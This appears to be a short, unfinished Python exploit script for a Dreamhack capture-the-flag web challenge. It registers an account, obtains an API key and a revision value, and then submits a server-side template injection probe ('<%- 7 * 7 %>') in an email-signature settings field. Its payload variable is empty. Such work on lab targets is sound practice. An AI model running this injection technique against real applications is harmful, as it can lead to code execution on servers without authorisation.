import requests
import json
import string

url = 'http://host3.dreamhack.games:19176/'
s = requests.Session()

# login
creds = {
    'username': 'hacked123',
    'password': 'hacked123'
}

res = s.post(f'{url}/api/register', json=creds)
res = s.post(f'{url}/api/login', json=creds)

assert res.status_code == 200
print("> Logged in")

# get revision
res = s.post(f"{url}/api/profile-api-key")

api_key = res.json()['apiKey']
print("> API key:", api_key)

res = s.get(f'{url}/api/profile-sync', headers={
    'Authorization': f'Bearer {api_key}'
})

revision = res.json()['revision']
print("> Revision:", revision)

payload = ''''''

res = s.post(f'{url}/api/settings', json={
    "theme": "light",
    "emailSignature": "<%- 7 * 7 %>"
})

print(res.text)